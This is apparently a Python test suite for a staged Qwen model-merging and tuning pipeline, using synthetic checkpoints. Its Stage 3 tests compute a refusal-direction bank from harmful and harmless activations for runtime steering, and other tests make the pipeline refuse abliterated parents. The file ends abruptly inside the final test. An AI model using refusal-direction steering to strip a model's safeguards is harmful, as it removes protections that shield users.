#!/usr/bin/env python3
"""CPU unit & end-to-end dry-run test suite for UNIFIED-QWEN-TUNE-SCRIPT-1.

Covers all 7 stage contracts (Stages 0-6) in `scripts/models/unified_qwen_tune.py`:
  - Multi-shard BF16 safetensors streaming I/O & HF `safetensors` binary interop
  - Stage 0: Delta geometry (`r(L)`, cross-parent `c(L)`, XML template audit) +
    fail-closed `DARE <= 0.002` norm & sparsity PASS / FAIL gates
  - Stage 1: Signal `lm_head.weight` orthogonal blend + paper-exact NaN-free FP32
    3D `conv1d` DELLA (`della_magprune_exact` on all-zero / tiny-norm / zero-var slices)
  - Stage 2: Dense rank-1 + sparse K-column WSP edits + bit-exact SHA-256 diff,
    round-trip verification, and tamper detection
  - Stage 3: `maya-ik2` Arditi dual orthonormal refusal-direction bank hook,
    `KL < 0.10` & WSP cosine `< 0.20` gates, and unconditional rejection of
    Gabliteration / OBLITERATUS
  - Stage 4: 4-metric Greedy-Soup selector integrated with `quant_loopchk.py`
    (`kld`, `kld_h80`, `r_len`, `termination_and_loop`)
  - Stage 5: `Looped-Qwen3.8` (`T=3 + LoopCD-Hidden`) adapter/MTP wiring, WSP
    loop-overlap schedules, `rms_match`, and LoRA diagonal gauge conjugation
  - Stage 6: SpecZip (`speczip_codec.py`) + D-PACE post-merge drafter handoff
  - OP-D1 hard gate: `--enable-qwopus` refused without valid signed receipt
    (`status="approved"` + matching SHA-256), plus unconditional ban on
    Gabliteration / OBLITERATUS
  - Zero-rewrite `qwen4_27b` profile portability (direct `model_profile.yaml` + CLI)

Run with either:
  /mnt/raid0/llm/venvs/llama-gguf-convert/bin/python -m unittest -v tests/test_unified_qwen_tune.py
  /workspace/repos/epyc-orchestrator/.venv/bin/python -m pytest -v tests/test_unified_qwen_tune.py
"""
from __future__ import annotations

import json
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

import numpy as np

_REPO_ROOT = Path(__file__).resolve().parents[1]
_MODELS_DIR = _REPO_ROOT / "scripts" / "models"
_BENCH_DIR = _REPO_ROOT / "scripts" / "benchmark"
_PROFILE_YAML = _REPO_ROOT / "scripts" / "speculative" / "dflash2_ft" / "model_profile.yaml"

for _p in (_MODELS_DIR, _BENCH_DIR):
    if str(_p) not in sys.path:
        sys.path.insert(0, str(_p))

import quant_loopchk as ql  # noqa: E402
import unified_qwen_tune as uqt  # noqa: E402


def _write_signed_qwopus_receipt(
    path: Path,
    *,
    status: str = "approved",
    operator: str = "operator-test",
    signed_at: str = "2026-11-30T10:00:00Z",
    qwopus_exclusion_lifted: bool = True,
    tamper_sha: bool = False,
) -> tuple[Path, str]:
    receipt: dict[str, object] = {
        "decision_id": "OP-D1-OVERRIDE-TEST",
        "status": status,
        "operator": operator,
        "signed_at": signed_at,
        "scope": "lift_qwopus_exclusion" if qwopus_exclusion_lifted else "unrelated_scope",
        "qwopus_exclusion_lifted": qwopus_exclusion_lifted,
    }
    digest = uqt.compute_receipt_payload_sha256(receipt)
    receipt["payload_sha256"] = ("0" * 64) if tamper_sha else digest
    path.write_text(json.dumps(receipt, indent=2, sort_keys=True) + "\n", encoding="utf-8")
    return path, uqt.sha256_file(path)


class TestSafetensorsStreamingInterop(unittest.TestCase):
    def test_multishard_bf16_roundtrip_and_hf_safetensors_interop(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            out_dir = Path(td) / "ckpt"
            rng = np.random.default_rng(7)
            tensors = {
                "lm_head.weight": rng.normal(0.0, 0.3, (16, 16)).astype(np.float32),
                "model.language_model.layers.0.linear_attn.conv1d.weight": rng.normal(
                    0.0, 0.2, (12, 1, 4)
                ).astype(np.float32),
                "model.language_model.layers.32.mlp.down_proj.weight": rng.normal(
                    0.0, 0.2, (16, 32)
                ).astype(np.float32),
            }
            writer = uqt.ShardedSafetensorsWriter(out_dir, max_shard_bytes=600)
            for k, v in tensors.items():
                writer.add_f32(k, v, dtype="BF16")
            info = writer.finalize()
            self.assertGreater(info["n_shards"], 1)
            self.assertTrue((out_dir / "model.safetensors.index.json").is_file())

            with uqt.ShardedSafetensorsCheckpoint(out_dir) as ckpt:
                self.assertEqual(set(ckpt.keys()), set(tensors.keys()))
                for k, v in tensors.items():
                    got = ckpt.read_f32(k)
                    expected = uqt.bf16_to_f32(uqt.f32_to_bf16(v))
                    self.assertEqual(got.shape, v.shape)
                    np.testing.assert_array_equal(got, expected)

            # Verify binary compatibility with HuggingFace `safetensors` + `torch` when installed.
            try:
                import torch
                from safetensors import safe_open
                from safetensors.torch import save_file
            except ImportError:
                return

            idx = json.loads((out_dir / "model.safetensors.index.json").read_text(encoding="utf-8"))
            for name, shard_file in idx["weight_map"].items():
                with safe_open(str(out_dir / shard_file), framework="pt", device="cpu") as sf:
                    t = sf.get_tensor(name)
                    self.assertEqual(t.dtype, torch.bfloat16)
                    np.testing.assert_array_equal(
                        t.float().numpy(), uqt.bf16_to_f32(uqt.f32_to_bf16(tensors[name]))
                    )

            # Also verify our reader reads a shard created by `safetensors.torch.save_file`.
            hf_dir = Path(td) / "hf_written"
            hf_dir.mkdir()
            torch_t = torch.randn(10, 1, 4, dtype=torch.bfloat16)
            save_file({"conv.weight": torch_t}, str(hf_dir / "model.safetensors"))
            with uqt.ShardedSafetensorsCheckpoint(hf_dir) as ckpt:
                np.testing.assert_array_equal(ckpt.read_f32("conv.weight"), torch_t.float().numpy())


class TestStage0DeltaGeometryAndDareGate(unittest.TestCase):
    def test_stage0_dare_pass_and_cross_parent_cosine(self) -> None:
        prof = uqt.load_tune_profile(_PROFILE_YAML, profile_name="qwen38_27b")
        with tempfile.TemporaryDirectory() as td:
            fix = uqt.build_synthetic_multishard_fixture(
                Path(td) / "fix", profile=prof, trunk_delta_scale=0.0007, seed=11
            )
            parents = [
                uqt.ParentSpec(name="signal_lm_head", path=fix["signal_dir"], scope="lm_head_only"),
                uqt.ParentSpec(name="trunk_sft", path=fix["trunk_dir"], scope="trunk_only"),
            ]
            s0 = uqt.stage_0_delta_geometry(
                base_dir=fix["base_dir"],
                parents=parents,
                profile=prof,
                requested_method="auto",
                strict_dare_gate=True,
            )
            self.assertTrue(s0["dare_gate_passed"])
            self.assertEqual(s0["dare_gate_status"], "PASS")
            self.assertEqual(s0["resolved_method"], "della_ties")
            self.assertEqual(s0["parents"]["signal_lm_head"]["modified_tensors"], ["lm_head.weight"])
            self.assertLessEqual(s0["parents"]["trunk_sft"]["effective_p90_abs_delta"], 0.002)
            self.assertIn("signal_lm_head__vs__trunk_sft", s0["cross_parent_layer_cosine_c"])

    def test_stage0_dare_fail_on_large_delta_norm_and_auto_fallback(self) -> None:
        prof = uqt.load_tune_profile(_PROFILE_YAML, profile_name="qwen38_27b")
        with tempfile.TemporaryDirectory() as td:
            # Heavy RL/CPT delta ~0.02 breaches DARE <= 0.002 boundary (arXiv:2311.03099v3 §4.6).
            fix = uqt.build_synthetic_multishard_fixture(
                Path(td) / "fix", profile=prof, trunk_delta_scale=0.025, seed=12
            )
            parents = [
                uqt.ParentSpec(name="trunk_heavy_rl", path=fix["trunk_dir"], scope="trunk_only")
            ]

            # Fail-closed when strict_dare_gate=True or when DARE/DELLA explicitly requested.
            with self.assertRaises(uqt.DareGateError):
                uqt.stage_0_delta_geometry(
                    base_dir=fix["base_dir"],
                    parents=parents,
                    profile=prof,
                    requested_method="auto",
                    strict_dare_gate=True,
                )
            for method in ("dare_ties", "della_ties"):
                with self.assertRaises(uqt.DareGateError):
                    uqt.stage_0_delta_geometry(
                        base_dir=fix["base_dir"],
                        parents=parents,
                        profile=prof,
                        requested_method=method,
                    )

            # In non-strict `auto` mode, DARE/DELLA are disabled and deterministic TIES is selected.
            s0 = uqt.stage_0_delta_geometry(
                base_dir=fix["base_dir"],
                parents=parents,
                profile=prof,
                requested_method="auto",
                strict_dare_gate=False,
            )
            self.assertFalse(s0["dare_gate_passed"])
            self.assertEqual(s0["dare_gate_status"], "FAIL")
            self.assertEqual(s0["resolved_method"], "ties")

            # Stage 1 must also refuse stochastic DELLA if given a failed Stage 0 report.
            with self.assertRaises(uqt.DareGateError):
                uqt.stage_1_stream_merge(
                    base_dir=fix["base_dir"],
                    parents=parents,
                    out_dir=Path(td) / "out_fail",
                    profile=prof,
                    stage0_report=s0,
                    merge_method="della_ties",
                )

    def test_stage0_dare_fail_on_sparse_large_delta_and_sparsity_breach(self) -> None:
        prof = uqt.load_tune_profile(
            _PROFILE_YAML,
            profile_name="qwen38_27b",
            overrides=["gates.dare_min_sparsity=0.50"],
        )
        with tempfile.TemporaryDirectory() as td:
            # 1) Dense small delta (|delta| <= 0.0018, > 1 BF16 ULP at |W|~0.2) breaches dare_min_sparsity=0.50.
            fix = uqt.build_synthetic_multishard_fixture(
                Path(td) / "fix_dense", profile=prof, trunk_delta_scale=0.0018, seed=13
            )
            with self.assertRaises(uqt.DareGateError) as ctx:
                uqt.stage_0_delta_geometry(
                    base_dir=fix["base_dir"],
                    parents=[uqt.ParentSpec(name="dense_sft", path=fix["trunk_dir"], scope="trunk_only")],
                    profile=prof,
                    strict_dare_gate=True,
                )
            self.assertIn("delta_sparsity", str(ctx.exception))

            # 2) Sparse huge delta: only 5% entries modified, each by 0.05 (overall p90 == 0,
            #    but nonzero p90 == 0.05 > 0.002 -> must still FAIL closed!).
            prof_no_sp = uqt.load_tune_profile(_PROFILE_YAML, profile_name="qwen38_27b")
            sparse_bad_dir = Path(td) / "sparse_huge"
            with uqt.ShardedSafetensorsCheckpoint(fix["base_dir"]) as base_ckpt:
                w = uqt.ShardedSafetensorsWriter(sparse_bad_dir, max_shard_bytes=2048)
                for k in base_ckpt.keys():
                    arr = base_ckpt.read_f32(k)
                    if k == fix["dense_wsp_tensor"]:
                        flat = arr.reshape(-1)
                        flat[: max(1, flat.size // 20)] += 0.05
                    w.add_f32(k, arr, dtype="BF16")
                w.finalize()

            with self.assertRaises(uqt.DareGateError):
                uqt.stage_0_delta_geometry(
                    base_dir=fix["base_dir"],
                    parents=[uqt.ParentSpec(name="sparse_huge", path=sparse_bad_dir, scope="trunk_only")],
                    profile=prof_no_sp,
                    strict_dare_gate=True,
                )

    def test_stage0_template_wire_format_audit_and_signal_scope_guard(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            d = Path(td)
            (d / "chat_template.jinja").write_text(
                '<tool_call>{"name": "f", "arguments": {}}</tool_call>' + (" " * 700),
                encoding="utf-8",
            )
            res = uqt.audit_chat_template(d, expected_wire_format="xml_function")
            self.assertEqual(res["wire_format"], "json_function_confound")
            self.assertFalse(res["matches_expected"])

            (d / "chat_template.jinja").write_text("<|im_start|>assistant\n<think>\n\n</think>", encoding="utf-8")
            res2 = uqt.audit_chat_template(d, expected_wire_format="xml_function")
            self.assertEqual(res2["wire_format"], "stripped_no_tools")
            self.assertFalse(res2["matches_expected"])

            # Signal lm_head_only parent modifying a trunk tensor must fail closed.
            prof = uqt.load_tune_profile(_PROFILE_YAML, profile_name="qwen38_27b")
            fix = uqt.build_synthetic_multishard_fixture(d / "fix", profile=prof, seed=14)
            with self.assertRaises(uqt.VerificationError):
                uqt.stage_0_delta_geometry(
                    base_dir=fix["base_dir"],
                    parents=[uqt.ParentSpec(name="bad_signal", path=fix["trunk_dir"], scope="lm_head_only")],
                    profile=prof,
                )


class TestStage1SignalAndNaNFree3DConv1dDella(unittest.TestCase):
    def test_della_3d_conv1d_edge_cases_nan_free_and_unbiased(self) -> None:
        # Realistic Qwen3.8 GDN conv1d shape (C, 1, 4) with pathological rows:
        # all-zero, tiny-norm (1e-14 & 1e-35), constant non-zero (zero-variance), and normal.
        rng = np.random.default_rng(42)
        conv = rng.normal(0.0, 0.001, (64, 1, 4)).astype(np.float32)
        conv[0, :, :] = 0.0
        conv[1, :, :] = 1e-14
        conv[2, :, :] = 1e-35
        conv[3, :, :] = 0.0005  # constant row -> zero variance
        conv[4, :, :] = -0.0005  # negative constant row -> zero variance

        # Also test paper §2.2 edge parameters (density=0.2, epsilon=0.2) that crashed mergekit!
        out, stats = uqt.della_magprune_exact(conv, density=0.20, epsilon=0.20, rng=rng)
        self.assertEqual(out.shape, conv.shape)
        self.assertEqual(out.dtype, np.float32)
        self.assertTrue(np.all(np.isfinite(out)))
        self.assertEqual(stats["nan_count"], 0)
        self.assertEqual(stats["inf_count"], 0)
        self.assertTrue(stats["was_3d_conv1d"])
        self.assertGreaterEqual(stats["zero_norm_rows"], 3)
        self.assertGreaterEqual(stats["zero_var_rows"], 2)
        # Zero-norm rows remain identically zero.
        np.testing.assert_array_equal(out[0], 0.0)
        np.testing.assert_array_equal(out[1], 0.0)
        np.testing.assert_array_equal(out[2], 0.0)

        # Entirely all-zero 3D conv1d tensor -> 0 NaN, exact zeros.
        zeros_3d = np.zeros((16, 1, 4), dtype=np.float32)
        z_out, z_stats = uqt.della_magprune_exact(zeros_3d, density=0.50, epsilon=0.20, rng=rng)
        self.assertTrue(np.all(z_out == 0.0))
        self.assertEqual(z_stats["nan_count"], 0)

        # Degenerate singleton (16, 1, 1) 3D tensor -> 0 NaN.
        sing_3d = rng.normal(0.0, 0.001, (16, 1, 1)).astype(np.float32)
        s_out, s_stats = uqt.della_magprune_exact(sing_3d, density=0.50, epsilon=0.20, rng=rng)
        self.assertEqual(s_out.shape, sing_3d.shape)
        self.assertTrue(np.all(np.isfinite(s_out)))
        self.assertEqual(s_stats["nan_count"], 0)

        # Monte-Carlo unbiasedness proof (fixes mergekit Bug 1 global-L1 distortion):
        # E[della_magprune_exact(delta)] == delta elementwise.
        probe = np.array([[0.0001, 0.0004, 0.0008, 0.0015]], dtype=np.float32)
        acc = np.zeros_like(probe, dtype=np.float64)
        n_mc = 4000
        mc_rng = np.random.default_rng(123)
        for _ in range(n_mc):
            sample, _ = uqt.della_magprune_exact(probe, density=0.50, epsilon=0.40, rng=mc_rng)
            acc += sample
        mean_est = acc / n_mc
        np.testing.assert_allclose(mean_est, probe, rtol=0.06, atol=2e-5)

    def test_stage1_signal_lm_head_blend_preserves_frozen_and_tagalongs(self) -> None:
        prof = uqt.load_tune_profile(_PROFILE_YAML, profile_name="qwen38_27b")
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            fix = uqt.build_synthetic_multishard_fixture(root / "fix", profile=prof, seed=21)
            parents = [
                uqt.ParentSpec(name="signal_lm_head", path=fix["signal_dir"], scope="lm_head_only", beta=0.5),
                uqt.ParentSpec(name="trunk_sft", path=fix["trunk_dir"], scope="trunk_only", weight=1.0),
            ]
            s0 = uqt.stage_0_delta_geometry(base_dir=fix["base_dir"], parents=parents, profile=prof)
            s1 = uqt.stage_1_stream_merge(
                base_dir=fix["base_dir"],
                parents=parents,
                out_dir=root / "merged",
                profile=prof,
                stage0_report=s0,
                max_shard_bytes=2048,
            )
            self.assertTrue(s1["nan_inf_verified"])
            self.assertEqual(len(s1["lm_head_blends"]), 1)
            self.assertGreater(len(s1["conv1d_della_checks"]), 0)
            for chk in s1["conv1d_della_checks"]:
                self.assertEqual(chk["nan_count"], 0)
                self.assertEqual(chk["inf_count"], 0)

            # Verify tagalong files including preprocessor_config.json & vocab.json copied from base.
            for fname in ("config.json", "chat_template.jinja", "preprocessor_config.json", "vocab.json"):
                self.assertIn(fname, s1["tagalong_files_copied"])
                self.assertTrue((root / "merged" / fname).is_file())

            # Verify lm_head was blended at exact beta=0.5 and frozen tensors are bit-identical.
            with (
                uqt.ShardedSafetensorsCheckpoint(fix["base_dir"]) as b_ck,
                uqt.ShardedSafetensorsCheckpoint(fix["signal_dir"]) as s_ck,
                uqt.ShardedSafetensorsCheckpoint(root / "merged") as m_ck,
            ):
                expected_head = b_ck.read_f32("lm_head.weight") + 0.5 * (
                    s_ck.read_f32("lm_head.weight") - b_ck.read_f32("lm_head.weight")
                )
                np.testing.assert_array_equal(
                    m_ck.read_f32("lm_head.weight"),
                    uqt.bf16_to_f32(uqt.f32_to_bf16(expected_head)),
                )
                for frozen_key in (
                    "model.language_model.embed_tokens.weight",
                    "model.language_model.norm.weight",
                    "mtp.layers.0.mlp.down_proj.weight",
                    "model.visual.blocks.0.attn.qkv.weight",
                ):
                    self.assertEqual(b_ck.tensor_sha256(frozen_key), m_ck.tensor_sha256(frozen_key))


class TestStage2WSPAndSHA256RoundTrip(unittest.TestCase):
    def test_dense_and_sparse_wsp_sha256_roundtrip_and_tamper_detection(self) -> None:
        prof = uqt.load_tune_profile(_PROFILE_YAML, profile_name="qwen38_27b")
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            fix = uqt.build_synthetic_multishard_fixture(root / "fix", profile=prof, seed=31)
            rng = np.random.default_rng(31)
            h_dim, ff_dim = fix["hidden_size"], fix["ff_size"]

            # Test thinking-OFF input orthogonalization explicitly.
            nothink_basis = rng.standard_normal((ff_dim, 2)).astype(np.float32)
            dense_edits = {
                fix["dense_wsp_tensor"]: {
                    "d_vec": rng.standard_normal(h_dim).astype(np.float32),
                    "u_vec": rng.standard_normal(ff_dim).astype(np.float32),
                    "n_w": 2.0,
                    "alpha": 0.10,
                    "u_nothink_basis": nothink_basis,
                }
            }
            sparse_edits = {
                fix["sparse_wsp_tensor"]: {
                    "u_dir": rng.standard_normal(h_dim).astype(np.float32),
                    "act_diff": rng.standard_normal(ff_dim).astype(np.float32),
                    "k_cols": 6,
                    "alpha": 2.5,
                }
            }
            s2 = uqt.stage_2_wsp_edit(
                in_dir=fix["base_dir"],
                out_dir=root / "wsp_out",
                profile=prof,
                dense_edits=dense_edits,
                sparse_edits=sparse_edits,
                max_shard_bytes=2048,
                seed=31,
            )
            self.assertTrue(s2["roundtrip"]["roundtrip_verified"])
            self.assertEqual(s2["edited_tensor_count"], 2)
            self.assertEqual(s2["roundtrip"]["verified_edited_tensors"], 2)

            manifest = json.loads(Path(s2["manifest_path"]).read_text(encoding="utf-8"))
            self.assertEqual(
                manifest["edited_tensors"][fix["dense_wsp_tensor"]]["encoding"],
                "lowrank_plus_fixup",
            )
            self.assertEqual(
                manifest["edited_tensors"][fix["sparse_wsp_tensor"]]["encoding"],
                "sparse",
            )
            # Random orthogonal control cosine must be near 0 (< 1e-6).
            ctrl_cos = s2["random_orthogonal_controls"][fix["dense_wsp_tensor"]]["orthogonal_cos_with_d"]
            self.assertLess(ctrl_cos, 1e-6)

            # Verify thinking-OFF orthogonality mathematically on the dense rank-1 delta.
            with (
                uqt.ShardedSafetensorsCheckpoint(fix["base_dir"]) as pre_c,
                uqt.ShardedSafetensorsCheckpoint(root / "wsp_out") as post_c,
            ):
                w_pre = pre_c.read_f32(fix["dense_wsp_tensor"])
                w_post_exact, _ = uqt.apply_dense_rank1_wsp(
                    w_pre,
                    d_vec=dense_edits[fix["dense_wsp_tensor"]]["d_vec"],
                    u_vec=dense_edits[fix["dense_wsp_tensor"]]["u_vec"],
                    n_w=2.0,
                    alpha=0.10,
                    u_nothink_basis=nothink_basis,
                )
                delta_mat = (w_post_exact - w_pre).astype(np.float64)
                shift_on_nothink = delta_mat @ nothink_basis.astype(np.float64)
                self.assertLess(float(np.max(np.abs(shift_on_nothink))), 1e-5)
                self.assertNotEqual(
                    pre_c.tensor_sha256(fix["sparse_wsp_tensor"]),
                    post_c.tensor_sha256(fix["sparse_wsp_tensor"]),
                )

            # Tamper detection: corrupting diff archive must fail closed.
            diff_p = Path(s2["diff_archive_path"])
            raw_npz = bytearray(diff_p.read_bytes())
            raw_npz[-1] ^= 0xFF
            diff_p.write_bytes(bytes(raw_npz))
            with self.assertRaises(uqt.VerificationError):
                uqt.verify_wsp_roundtrip(
                    pre_edit_dir=fix["base_dir"],
                    post_edit_dir=root / "wsp_out",
                    manifest_path=s2["manifest_path"],
                )

    def test_sparse_wsp_high_alpha_guard_and_post_loop_schedule(self) -> None:
        prof = uqt.load_tune_profile(_PROFILE_YAML, profile_name="qwen38_27b")
        rng = np.random.default_rng(32)
        w = rng.normal(0.0, 0.2, (16, 32)).astype(np.float32)
        u_dir = rng.standard_normal(16).astype(np.float32)
        with self.assertRaises(uqt.PolicyViolationError):
            uqt.apply_sparse_col_wsp(w, u_dir=u_dir, k_cols=4, alpha=6.0)

        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            fix = uqt.build_synthetic_multishard_fixture(root / "fix", profile=prof, seed=33)
            # Layer 32 sits inside loop core [24, 40) -> post_loop_only must skip it.
            s2_post = uqt.stage_2_wsp_edit(
                in_dir=fix["base_dir"],
                out_dir=root / "post_only",
                profile=prof,
                dense_edits={
                    fix["dense_wsp_tensor"]: {
                        "d_vec": rng.standard_normal(16).astype(np.float32),
                        "u_vec": rng.standard_normal(32).astype(np.float32),
                        "n_w": 1.0,
                    }
                },
                wsp_schedule="post_loop_only",
                max_shard_bytes=2048,
            )
            self.assertEqual(s2_post["edited_tensor_count"], 0)
            self.assertTrue(s2_post["roundtrip"]["roundtrip_verified"])


class TestStage3ArditiAndPolicyEnforcement(unittest.TestCase):
    def test_arditi_bank_orthonormality_wsp_orthog_and_bell_taper(self) -> None:
        prof = uqt.load_tune_profile(_PROFILE_YAML, profile_name="qwen38_27b")
        rng = np.random.default_rng(41)
        dim = 32
        d_cc = rng.standard_normal(dim).astype(np.float32)
        # Deliberately align harmful_off partly with d_cc to verify Gram-Schmidt protection!
        visit_acts = {}
        for v in (25, 32, 39):
            visit_acts[v] = {
                "harmful_off": rng.standard_normal(dim) + 2.5 * d_cc,
                "harmless_off": rng.standard_normal(dim) + 0.5,
                "harmful_on": rng.standard_normal(dim) - 1.5 * d_cc,
                "harmless_on": rng.standard_normal(dim) + 0.5,
            }
        with tempfile.TemporaryDirectory() as td:
            res = uqt.stage_3_arditi_bank(
                out_dir=Path(td) / "arditi",
                profile=prof,
                visit_activations=visit_acts,
                wsp_directions_by_layer={32: d_cc.tolist()},
                harmless_kld=0.045,
                bell_taper_beta=0.3,
            )
            self.assertEqual(res["permanent_weight_edits"], 0)
            self.assertTrue(res["runtime_external_bank"])
            self.assertLess(res["orthonormality_max_err"], 1e-5)
            self.assertLess(res["harmless_mean_max_abs_dot"], 1e-5)
            self.assertLess(res["wsp_max_abs_cos_post"], 1e-5)
            self.assertGreater(res["wsp_max_abs_cos_pre"], 0.20)
            # Bug-fixed 1-based bell taper must stay strictly positive even on visits 25..39!
            for sc in res["per_visit_scales"].values():
                self.assertGreater(sc, 0.0)
            # Unsteered visits must remain exact zero in saved bank.
            with np.load(res["bank_path"]) as npz:
                dirs = npz["directions"]
                self.assertEqual(dirs.shape, (dim, 2, 64))
                np.testing.assert_array_equal(dirs[:, :, 0], 0.0)
                np.testing.assert_array_equal(dirs[:, :, 63], 0.0)

            # Harmless KLD >= 0.10 must fail closed.
            with self.assertRaises(uqt.VerificationError):
                uqt.stage_3_arditi_bank(
                    out_dir=Path(td) / "arditi_bad_kl",
                    profile=prof,
                    visit_activations=visit_acts,
                    harmless_kld=0.114,  # Gabliteration Qwen3-4B-Thinking failure level
                )

    def test_op_d1_qwopus_hard_gate_and_unconditional_gabliteration_obliteratus_ban(self) -> None:
        prof = uqt.load_tune_profile(_PROFILE_YAML, profile_name="qwen38_27b")
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            fix = uqt.build_synthetic_multishard_fixture(root / "fix", profile=prof, seed=51)
            qwopus_parent = uqt.ParentSpec(
                name="qwopus_flash",
                repo="Jackrong/Qwopus3.8-27B-Flash",
                path=fix["trunk_dir"],
                scope="trunk_only",
            )

            # 1) Default (--enable-qwopus OFF): Qwopus parent MUST be refused.
            with self.assertRaises(uqt.PolicyViolationError):
                uqt.stage_0_delta_geometry(
                    base_dir=fix["base_dir"],
                    parents=[qwopus_parent],
                    profile=prof,
                    enable_qwopus=False,
                )

            # 2) --enable-qwopus ON without receipt: MUST be refused.
            with self.assertRaises(uqt.PolicyViolationError):
                uqt.stage_0_delta_geometry(
                    base_dir=fix["base_dir"],
                    parents=[qwopus_parent],
                    profile=prof,
                    enable_qwopus=True,
                    qwopus_override_receipt=None,
                )

            # 3) Pending status receipt: MUST be refused.
            pending_p, _ = _write_signed_qwopus_receipt(root / "pending.json", status="pending")
            with self.assertRaises(uqt.PolicyViolationError):
                uqt.verify_qwopus_override_receipt(pending_p)

            # 4) Tampered payload_sha256: MUST be refused.
            tampered_p, _ = _write_signed_qwopus_receipt(root / "tampered.json", tamper_sha=True)
            with self.assertRaises(uqt.PolicyViolationError):
                uqt.verify_qwopus_override_receipt(tampered_p)

            # 5) File SHA-256 mismatch: MUST be refused.
            good_p, good_file_sha = _write_signed_qwopus_receipt(root / "approved.json")
            with self.assertRaises(uqt.PolicyViolationError):
                uqt.verify_qwopus_override_receipt(good_p, expected_file_sha256="a" * 64)

            # 6) Valid signed receipt (status=approved + matching SHA-256): PASSES OP-D1 check!
            s0_ok = uqt.stage_0_delta_geometry(
                base_dir=fix["base_dir"],
                parents=[qwopus_parent],
                profile=prof,
                enable_qwopus=True,
                qwopus_override_receipt=good_p,
                qwopus_receipt_sha256=good_file_sha,
            )
            self.assertTrue(s0_ok["policy"]["op_d1_qwopus_enabled"])
            self.assertEqual(s0_ok["policy"]["qwopus_override_receipt"]["status"], "approved")

            # 7) CLI subprocess check: --enable-qwopus without receipt MUST exit non-zero!
            proc = subprocess.run(
                [
                    sys.executable,
                    str(_MODELS_DIR / "unified_qwen_tune.py"),
                    "--profile",
                    str(_PROFILE_YAML),
                    "--profile-name",
                    "qwen38_27b",
                    "--out-dir",
                    str(root / "cli_refused"),
                    "--dry-run-synthetic",
                    "--enable-qwopus",
                ],
                capture_output=True,
                text=True,
                check=False,
            )
            self.assertNotEqual(proc.returncode, 0)
            self.assertIn("OP-D1 violation", proc.stderr)

            # 8) Unconditional rejection of Gabliteration & OBLITERATUS (even WITH valid Qwopus receipt!).
            for bad_name, bad_repo in (
                ("obliteratus_parent", "OBLITERATUS/Qwen3.8-27B-OBLITERATED"),
                ("gabliteration_parent", "user/Qwen3.8-27B-Gabliterated"),
            ):
                with self.assertRaises(uqt.PolicyViolationError):
                    uqt.stage_0_delta_geometry(
                        base_dir=fix["base_dir"],
                        parents=[uqt.ParentSpec(name=bad_name, repo=bad_repo, path=fix["trunk_dir"])],
                        profile=prof,
                        enable_qwopus=True,
                        qwopus_override_receipt=good_p,
                    )

            # Also reject checkpoint carrying abliteration_metadata.json on disk.
            ablit_dir = root / "sneaky_ckpt"
            ablit_dir.mkdir()
            (ablit_dir / "abliteration_metadata.json").write_text(
                json.dumps({"kl_divergence": 0.9624, "spectral_certification": "RED"}),
                encoding="utf-8",
            )
            with self.assertRaises(uqt.PolicyViolationError):
                uqt.stage_0_delta_geometry(
                    base_dir=fix["base_dir"],
                    parents=[uqt.ParentSpec(name="clean_looking_name", path=ablit_dir)],
                    profile=prof,
                )

            # And reject Gabliteration / OBLITERATUS methods directly in Stage 3.
            for bad_method in ("gabliteration", "obliteratus", "ridge_svd", "permanent_weight_abliteration"):
                with self.assertRaises(uqt.PolicyViolationError):
                    uqt.stage_3_arditi_bank(
                        out_dir=root / f"bad_{bad_method}",
                        profile=prof,
                        visit_activations={},
                        method=bad_method,
                    )


class TestStages4To6AndQwen4Portability(unittest.TestCase):
    def test_stage4_greedy_soup_quant_loopchk_integration(self) -> None:
        prof = uqt.load_tune_profile(_PROFILE_YAML, profile_name="qwen38_27b")
        ref_g = [ql.make_benign_math_fixture(prompt_id=f"p{i}", motif_repeats=8, spacer_len=15, wrong=False) for i in range(4)]
        cand_good = [ql.make_benign_math_fixture(prompt_id=f"p{i}", motif_repeats=7, spacer_len=15, wrong=False) for i in range(4)]
        cand_loop = [
            ql.make_synthetic_looping_canary(prompt_id="p0", repeats=22, wrong=True),
            *[ql.make_benign_math_fixture(prompt_id=f"p{i}", motif_repeats=8, spacer_len=15, wrong=False) for i in range(1, 4)],
        ]
        tf_ref, tf_good = ql.make_kld_h80_fixture(
            n_tokens=60,
            low_ent_p=(0.99, 0.01),
            low_ent_q=(0.982, 0.018),
            high_ent_p=(0.50, 0.50),
            high_ent_q=(0.53, 0.47),
        )
        tf_ref_h80, tf_h80_amp = ql.make_kld_h80_fixture(
            n_tokens=60,
            low_ent_p=(0.99, 0.01),
            low_ent_q=(0.99, 0.01),
            high_ent_p=(0.50, 0.50),
            high_ent_q=(0.65, 0.35),
        )

        with tempfile.TemporaryDirectory() as td:
            res = uqt.stage_4_greedy_soup(
                candidates=[
                    {
                        "candidate_id": "cand_top",
                        "val_score": 0.870,
                        "xml_tool_parse_rate": 1.0,
                        "greedy_ref": ref_g,
                        "greedy_cand": cand_good,
                        "serving_ref": ref_g,
                        "serving_cand": cand_good,
                        "teacher_forced_pairs": [(tf_ref, tf_good)],
                    },
                    {
                        "candidate_id": "cand_soup_helper",
                        "val_score": 0.865,
                        "soup_val_score": 0.878,
                        "xml_tool_parse_rate": 1.0,
                        "greedy_ref": ref_g,
                        "greedy_cand": cand_good,
                        "serving_ref": ref_g,
                        "serving_cand": cand_good,
                        "teacher_forced_pairs": [(tf_ref, tf_good)],
                    },
                    {
                        "candidate_id": "cand_loop_fail",
                        "val_score": 0.900,
                        "xml_tool_parse_rate": 1.0,
                        "greedy_ref": ref_g,
                        "greedy_cand": cand_loop,
                        "serving_ref": ref_g,
                        "serving_cand": cand_good,
                        "teacher_forced_pairs": [(tf_ref, tf_good)],
                    },
                    {
                        "candidate_id": "cand_q4_vcache_fail",
                        "val_score": 0.890,
                        "kv_cache_dtype": "q4_0",
                        "xml_tool_parse_rate": 1.0,
                        "greedy_ref": ref_g,
                        "greedy_cand": cand_good,
                        "serving_ref": ref_g,
                        "serving_cand": cand_good,
                        "teacher_forced_pairs": [(tf_ref, tf_good)],
                    },
                    {
                        "candidate_id": "cand_json_template_fail",
                        "val_score": 0.885,
                        "xml_tool_parse_rate": 0.50,
                        "greedy_ref": ref_g,
                        "greedy_cand": cand_good,
